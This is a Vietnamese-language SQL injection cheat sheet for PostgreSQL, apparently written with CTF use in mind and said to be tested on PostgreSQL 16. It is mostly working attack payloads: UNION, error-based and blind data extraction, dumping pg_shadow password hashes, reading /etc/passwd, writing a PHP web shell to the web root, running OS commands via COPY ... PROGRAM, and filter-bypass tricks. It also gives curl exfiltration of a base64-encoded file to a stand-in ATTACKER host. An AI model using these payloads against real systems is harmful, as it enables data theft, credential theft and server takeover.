# PostgreSQL

PostgreSQL hay đi kèm các bài viết bằng Python (Django, Flask) hoặc Node.js. Điểm đáng chú ý nhất: **thường cho phép stacked queries**, và nếu người dùng cơ sở dữ liệu là superuser thì bạn **chạy được lệnh hệ điều hành** chỉ bằng SQL.

> **Đã chạy thử** trên PostgreSQL 16 cho mọi payload trong trang, trừ những chỗ ghi "chưa thử".

## Mục lục

- [Thông tin chung](#thông-tin-chung)
- [Liệt kê schema, bảng, cột](#liệt-kê-schema-bảng-cột)
- [UNION mẫu](#union-mẫu)
- [Error-based](#error-based)
- [Blind](#blind)
- [Stacked queries](#stacked-queries)
- [Đọc và ghi tệp](#đọc-và-ghi-tệp)
- [Chạy lệnh](#chạy-lệnh)
- [Out-of-band](#out-of-band)
- [Vượt bộ lọc](#vượt-bộ-lọc)
- [Bẫy hay gặp](#bẫy-hay-gặp)

## Thông tin chung

| Mục đích | Cú pháp |
|---|---|
| Comment | `--` (không cần dấu cách), `/* ... */` (được lồng nhau) |
| Phiên bản | `version()` |
| Người dùng, cơ sở dữ liệu, schema | `current_user`, `current_database()`, `current_schema()` |
| Có phải superuser không | `current_setting('is_superuser')` trả về `on` hoặc `off` |
| Nối chuỗi | `'a'\|\|'b'`, `CONCAT('a','b')` |
| Cắt chuỗi, mã ký tự | `SUBSTRING(s,2,1)`, `substr(s,2,1)`, `ASCII('a')`, `CHR(65)` |
| Chuỗi không cần nháy đơn | `$$admin$$`, `$x$admin$x$`, `CHR(97)\|\|CHR(100)...`, `convert_from(decode('61646d696e','hex'),'UTF8')` |
| Chuỗi có escape | `E'\x61dmin'` là `admin` |
| Ép kiểu | `CAST(x AS int)` hoặc viết tắt `x::int` |
| Gộp nhiều dòng | `string_agg(cot, ',')` |

## Liệt kê schema, bảng, cột

```sql
SELECT string_agg(schema_name,',') FROM information_schema.schemata
SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public'
SELECT string_agg(tablename,',') FROM pg_catalog.pg_tables WHERE schemaname='public'
SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='users'
SELECT string_agg(usename||':'||coalesce(passwd,''),',') FROM pg_shadow      -- cần superuser
```

## UNION mẫu

PostgreSQL kiểm tra kiểu dữ liệu rất chặt. `UNION SELECT 'a','b'` sẽ lỗi nếu cột thứ hai là số, nên hãy bắt đầu bằng `NULL`:

```text
x' UNION SELECT NULL,NULL-- -
x' UNION SELECT version(),NULL-- -
x' UNION SELECT string_agg(username||':'||password,','),NULL FROM users-- -
x' UNION SELECT username,NULL FROM users LIMIT 1 OFFSET 1-- -
```

**Lấy cả bảng trong một lần** bằng các hàm XML có sẵn:

```text
x' UNION SELECT query_to_xml('select * from users',true,true,'')::text,NULL-- -
```

Hàm `database_to_xml(true,true,'')` còn xuất **toàn bộ cơ sở dữ liệu** thành XML. Rất tiện khi cơ sở dữ liệu nhỏ như trong CTF.

## Error-based

Ép một chuỗi sang số, PostgreSQL in nguyên chuỗi trong lỗi:

```text
x' AND 1=CAST((SELECT flag FROM flags) AS int)-- -
x' AND 1=(SELECT flag FROM flags)::int-- -
x' AND 1=CAST((SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public') AS int)-- -
```

Lỗi trả về: `invalid input syntax for type integer: "FLAG{...}"`. Không bị giới hạn độ dài như MySQL.

## Blind

**Kiểu đúng/sai:**

```text
Ao thun' AND ASCII(SUBSTRING((SELECT flag FROM flags),1,1))>69-- -
```

**Lỗi có điều kiện:**

```text
Ao thun' AND 1=(SELECT CASE WHEN (1=1) THEN 1/(SELECT 0) ELSE 1 END)-- -
```

Viết `1/(SELECT 0)` thay vì `1/0` để bộ tối ưu không tính trước phép chia hằng số.

**Thời gian:**

```text
x' AND (SELECT CASE WHEN (1=1) THEN pg_sleep(2) ELSE pg_sleep(0) END) IS NOT NULL-- -
Ao thun' AND 1=(SELECT 1 FROM pg_sleep(2))-- -
x'; SELECT pg_sleep(2)-- -                                        (stacked)
```

Cẩn thận với kiểu `'||pg_sleep(2)--`: nó chạy cho **từng dòng** của bảng. Bảng 2 dòng là chờ 4 giây, bảng lớn thì treo lâu.

## Stacked queries

Đa số thư viện (psycopg2 của Python, `pg_query` của PHP) gửi được nhiều câu lệnh trong một lần:

```text
x'; CREATE TABLE t(a text)-- -
x'; INSERT INTO users(username,password) VALUES ('toi','123')-- -
```

## Đọc và ghi tệp

Cần superuser hoặc vai trò `pg_read_server_files` (đọc), `pg_write_server_files` (ghi).

```text
x' UNION SELECT pg_read_file('/etc/passwd'),NULL-- -
x' UNION SELECT string_agg(f,','),NULL FROM pg_ls_dir('/') f-- -
```

Với stacked queries, có thêm cách dùng `COPY`:

```sql
CREATE TABLE doc(t text); COPY doc FROM '/etc/passwd'; SELECT string_agg(t,chr(10)) FROM doc;
COPY (SELECT '<?php system($_GET[0]); ?>') TO '/var/www/html/s.php';
```

Hoặc qua large object, phải làm **hai bước riêng** (gọi chung một câu sẽ lỗi "large object does not exist"):

```sql
SELECT lo_import('/etc/passwd');                  -- trả về một số OID, ví dụ 16420
SELECT convert_from(lo_get(16420),'UTF8');        -- đọc nội dung dưới dạng chữ
```

## Chạy lệnh

Superuser (hoặc vai trò `pg_execute_server_program`) chạy được lệnh hệ điều hành bằng `COPY ... PROGRAM`. Cần stacked queries:

```sql
CREATE TABLE cmd(o text); COPY cmd FROM PROGRAM 'id'; SELECT o FROM cmd;
COPY (SELECT '') TO PROGRAM 'id > /tmp/kq';
```

Câu thứ nhất đưa kết quả lệnh vào bảng để bạn đọc bằng UNION. Câu thứ hai không cần bảng, kết quả ghi ra tệp rồi đọc lại bằng `pg_read_file('/tmp/kq')`.

## Out-of-band

Khi có `COPY ... PROGRAM`, gửi dữ liệu ra ngoài bằng chính lệnh hệ điều hành (chưa thử):

```sql
COPY (SELECT '') TO PROGRAM 'nslookup ATTACKER';
COPY (SELECT '') TO PROGRAM 'curl https://ATTACKER/?d=$(cat /flag | base64 -w0)';
```

## Vượt bộ lọc

| Bị chặn | Thay bằng |
|---|---|
| Dấu cách | `/**/`, `%09`, `%0a`, `%0c`, `%0d` (không dùng được `%0b`), dấu ngoặc: `x'UNION(SELECT(version()),NULL)--` |
| Dấu nháy | `$$admin$$`, `$x$admin$x$`, `CHR(97)\|\|CHR(100)\|\|...` |
| Từ khoá dễ bị WAF nhận ra | Toán tử JSON: `Ao thun' AND '{"a":1}'::jsonb @> '{"a":1}'-- -` |
| `information_schema` | `pg_catalog.pg_tables`, `pg_catalog.pg_class` |
| Dấu phẩy | `SUBSTRING(s FROM 1 FOR 1)`, `LIMIT 1 OFFSET 0` |

## Bẫy hay gặp

- Kiểu dữ liệu: UNION và hai nhánh của `CASE` phải cùng kiểu. Dùng `NULL`, hoặc ép kiểu `::text`.
- `'||pg_sleep()` chạy theo từng dòng.
- `ORDER BY (CASE WHEN ... THEN name ELSE price END)` lỗi vì `name` là chữ còn `price` là số. Viết `ELSE CAST(price AS text)`.
- `LIMIT` và `OFFSET` nhận được truy vấn con: `LIMIT (SELECT CASE WHEN điều_kiện THEN 2 ELSE 1 END)`. Số dòng trả về cho biết điều kiện đúng hay sai.
